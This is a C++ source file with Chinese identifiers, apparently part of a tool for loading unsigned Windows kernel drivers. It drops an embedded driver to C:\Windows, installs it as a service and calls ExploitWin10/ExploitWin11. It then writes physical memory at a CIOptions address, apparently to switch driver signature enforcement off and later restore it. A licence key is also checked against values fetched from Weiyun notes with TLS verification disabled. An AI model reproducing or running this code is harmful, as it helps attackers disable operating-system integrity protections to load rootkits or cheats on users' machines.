// 无签加载.cpp : 定义静态库的函数。
//
#include "EVGA.h"
#include "PhysMem.h"
#include "WinVer.h"
#include "WMI.h"
#include "无签驱动文件.h"
#include "全局引用.h"
namespace Dr {
    std::wstring StringToWString(const std::string& str) {
        if (str.empty()) return L"";

        int wideLen = MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, nullptr, 0);
        if (wideLen == 0) return L"";

        std::wstring wideStr(wideLen - 1, 0);
        MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, &wideStr[0], wideLen);
        return wideStr;
    }
    char* WCharToChar(const wchar_t* wideStr) {
        if (wideStr == nullptr) return nullptr;

        int multiLen = WideCharToMultiByte(CP_UTF8, 0, wideStr, -1, nullptr, 0, nullptr, nullptr);
        if (multiLen == 0) return nullptr;

        char* multiStr = new char[multiLen];
        WideCharToMultiByte(CP_UTF8, 0, wideStr, -1, multiStr, multiLen, nullptr, nullptr);
        return multiStr;
    }

    wchar_t* CharToWChar(const char* str) {
        if (str == nullptr) return nullptr;

        int wideLen = MultiByteToWideChar(CP_UTF8, 0, str, -1, nullptr, 0);
        if (wideLen == 0) return nullptr;

        wchar_t* wideStr = new wchar_t[wideLen];
        MultiByteToWideChar(CP_UTF8, 0, str, -1, wideStr, wideLen);
        return wideStr;
    }

    void Wchar_tToString(std::string& szDst, wchar_t* wchar) {
        DWORD dwNum = WideCharToMultiByte(CP_OEMCP, NULL, wchar, -1, NULL, 0, NULL, FALSE);
        char* psText = new char[dwNum];
        WideCharToMultiByte(CP_OEMCP, NULL, wchar, -1, psText, dwNum, NULL, FALSE);
        szDst = psText;
        delete[] psText;
    }
    void StringToWstring(std::wstring& szDst, std::string str) {
        int len = MultiByteToWideChar(CP_ACP, 0, str.c_str(), -1, NULL, 0);
        wchar_t* wszUtf8 = new wchar_t[len + 1];
        memset(wszUtf8, 0, len * 2 + 2);
        MultiByteToWideChar(CP_ACP, 0, str.c_str(), -1, wszUtf8, len);
        szDst = wszUtf8;
        delete[] wszUtf8;
    }
    enum LibcurlFlag
    {
        Lf_None = 0,
        Lf_Download,
        Lf_Post,
        Lf_Get,
    };

    class CLibcurl {
    public:
        CLibcurl();
        ~CLibcurl();
        CURL* c_pCurl;
        static size_t WriteCallback(void* pBuffer, size_t nSize, size_t nMemByte, void* pParam);
        bool Get(const char* Url);
        string GetResPons() { return c_ResPons; }
    private:
        string c_ResPons;
        LibcurlFlag c_lfFlag;
    };
    CLibcurl::CLibcurl()
        : c_lfFlag(Lf_None)
    {
        c_pCurl = curl_easy_init();
        curl_easy_setopt(c_pCurl, CURLOPT_WRITEFUNCTION, WriteCallback);
        curl_easy_setopt(c_pCurl, CURLOPT_WRITEDATA, this);
    }

    CLibcurl::~CLibcurl()
    {
        curl_easy_cleanup(c_pCurl);
    }

    size_t CLibcurl::WriteCallback(void* pBuffer, size_t nSize, size_t nMemByte, void* pParam)
    {
        CLibcurl* pThis = (CLibcurl*)pParam;
        DWORD dwWritten = 0;
        switch (pThis->c_lfFlag)
        {
        case Lf_Get:
        {
            dwWritten = nSize * nMemByte;
            pThis->c_ResPons.append((const char*)pBuffer, dwWritten);
        }
        break;
        case Lf_None:
            break;
        }
        return dwWritten;
    }

    bool CLibcurl::Get(const char* Url)
    {
        if (strcmp(Url, "") == 0)
            return false;
        curl_easy_setopt(c_pCurl, CURLOPT_HTTPGET, 1);
        curl_easy_setopt(c_pCurl, CURLOPT_URL, Url);
        curl_easy_setopt(c_pCurl, CURLOPT_FOLLOWLOCATION, 1);//支持重定向
        curl_easy_setopt(c_pCurl, CURLOPT_SSL_VERIFYPEER, 0L);
        curl_easy_setopt(c_pCurl, CURLOPT_SSL_VERIFYHOST, 0L);
        c_lfFlag = Lf_Get;
        c_ResPons.clear();
        return CURLE_OK == curl_easy_perform(c_pCurl);
    }
    using namespace std;
    string GetCenterString(std::string str, std::string pre, std::string back)
    {
        if (str == "" || pre == "" || back == "")
            return "";
        int index_p, index_b;
        index_p = str.find(pre);
        if (index_p != std::string::npos)
        {
            index_p += pre.length();
            index_b = str.find(back, index_p);
            if (index_b != std::string::npos)
            {
                return str.substr(index_p, index_b - index_p);
            }
        }
        return "";
    }
    string GetStringFromWeiYun(const char* Url)
    {
        CLibcurl curl;
        std::string Result;
        std::string keyword = "note_title\":\"", keyword_2 = "\"";
        curl.Get(Url);
        Result = curl.GetResPons();
        Result = GetCenterString(Result, keyword, keyword_2);
        return Result;
    }
    int 微云解密(int 加密的数值)
    {
        string 动态算法文本1 = GetStringFromWeiYun(动态算法1);
        string 动态算法文本2 = GetStringFromWeiYun(动态算法2);
        int 动态算法1数值 = int(atoi(动态算法文本1.c_str()));
        int 动态算法2数值 = int(atoi(动态算法文本2.c_str()));
        int 解密后的数值 = 0;
        解密后的数值 = (加密的数值 - 动态算法2数值) * 动态算法2数值 / 动态算法1数值;
        return 解密后的数值;
    }

    ULONG 取微云笔记数值(const char* Url)
    {
        string 文本 = GetStringFromWeiYun(Url);
        ULONG 数值 = int(atoi(文本.c_str()));
        return 数值;
    }
    string 取微云字符串(const char* Url)
    {
        return GetStringFromWeiYun(Url);
    }
}
BOOL 驱动模式开(uint64_t Key)
{
    ULONG 微云笔记数值 = Dr::取微云笔记数值(微云数值验证);
    ULONG 验证数值 = Dr::微云解密(微云笔记数值);
    if (验证数值 != Key)
        return FALSE;
    /*
    bool Z盘存在情况 = 检查文件("Z:\\");
    if (Z盘存在情况)
    {
        bool 驱动存在状态 = 检查文件("Z:\\DrOnlyDrv.sys");
        if (!驱动存在状态)
        {
            size_t dataSize1 = sizeof(DrvData);
            FILE* file1;
            fopen_s(&file1, "Z:\\DrOnlyDrv.sys", "wb");
            if (file1 == nullptr) {
                return FALSE;
            }
            size_t elementsWritten1 = fwrite(DrvData, sizeof(unsigned char), dataSize1, file1);
            if (elementsWritten1 != dataSize1) {
                return FALSE;
            }
            fclose(file1);
        }
        DrvDevice = CreateFileA("\\\\.\\driver", GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
        if ((DrvDevice == INVALID_HANDLE_VALUE))
        {
            
            //关闭服务
            bool Stop_State = stopDvr(L"DrDrvOnly");
            //UnloadDriver
            bool Unload_State = unloadDvr(L"DrDrvOnly");
            bool Driver_Load_State = installDvr(L"Z:\\DrOnlyDrv.sys", L"DrDrvOnly");
            //printf("Driver_Load_State：%d\n", Driver_Load_State);
            if (!(Driver_Load_State))
                return FALSE;
            bool Service_Start_State = startDvr(L"DrDrvOnly");
            //printf("Service_Start_State：%d\n", Service_Start_State);
            if (!(Service_Start_State))
                return FALSE;
            //printf("启动成功\n");
            DrvDevice = CreateFileA("\\\\.\\driver", GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
            //printf("DrvDevice：%d\n", DrvDevice);
            if ((DrvDevice == INVALID_HANDLE_VALUE))
                return FALSE;
        }
        if (!CollectUnavailablePhysicalRanges())
        {
            return FALSE;
        }
        BOOL bIsWindows11 = IsWindows11();
        BOOL state = FALSE;
        if (!bIsWindows11)
            state = ExploitWin10(DrvDevice);
        else
            state = ExploitWin11(DrvDevice);
        return state;
    }
    */
    bool 驱动存在状态 = filesystem::exists("C:\\Windows\\DrOnlyDrv.sys");
    //printf("文件存在状态:%d\n", 驱动存在状态);
    if (!驱动存在状态) {
        size_t dataSize1 = sizeof(DrvData);
        FILE* file1;
        fopen_s(&file1, "C:\\Windows\\DrOnlyDrv.sys", "wb");
        if (file1 == nullptr) {
            return FALSE;
        }
        size_t elementsWritten1 = fwrite(DrvData, sizeof(unsigned char), dataSize1, file1);
        if (elementsWritten1 != dataSize1) {
            return FALSE;
        }
        fclose(file1);
    }
    DrvDevice = CreateFileA("\\\\.\\driver", GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
    //printf("DrvDevice：%d\n", DrvDevice);

    if ((DrvDevice == INVALID_HANDLE_VALUE))
    {
        //关闭服务
        bool Stop_State = stopDvrDr(L"DrDrvOnly");
        //UnloadDriver
        bool Unload_State = unloadDvrDr(L"DrDrvOnly");
        bool Driver_Load_State = installDvrDr(L"C:\\Windows\\DrOnlyDrv.sys", L"DrDrvOnly");
        //printf("Driver_Load_State：%d\n", Driver_Load_State);
        if (!(Driver_Load_State))
            return FALSE;
        bool Service_Start_State = startDvrDr(L"DrDrvOnly");
        //printf("Service_Start_State：%d\n", Service_Start_State);
        if (!(Service_Start_State))
            return FALSE;
        //printf("启动成功\n");
        DrvDevice = CreateFileA("\\\\.\\driver", GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
        //printf("DrvDevice：%d\n", DrvDevice);
        if ((DrvDevice == INVALID_HANDLE_VALUE))
            return FALSE;
    }
	if (!CollectUnavailablePhysicalRanges())
	{
		return FALSE;
	}
	BOOL bIsWindows11 = IsWindows11();
    BOOL state = FALSE;
	if (!bIsWindows11)
        state = ExploitWin10(DrvDevice);
	else
        state = ExploitWin11(DrvDevice);
	return state;
}

BOOL 驱动模式关()
{
	BOOL bIsWindows11 = IsWindows11();
	BOOL bRestore = FALSE;
	if (!bIsWindows11)
		bRestore = WritePhysicalMemory(DrvDevice, (PVOID)(dwCIOptions_Win10), (PBYTE)&dwRestore, 0x8, &dwSize);
	else
        bRestore = WritePhysicalMemory(DrvDevice, (PVOID)(dwPhysical_Win11), (PBYTE)&dwRestore, 0x8, &dwSize);
    CloseHandle(DrvDevice);
    return bRestore;
}

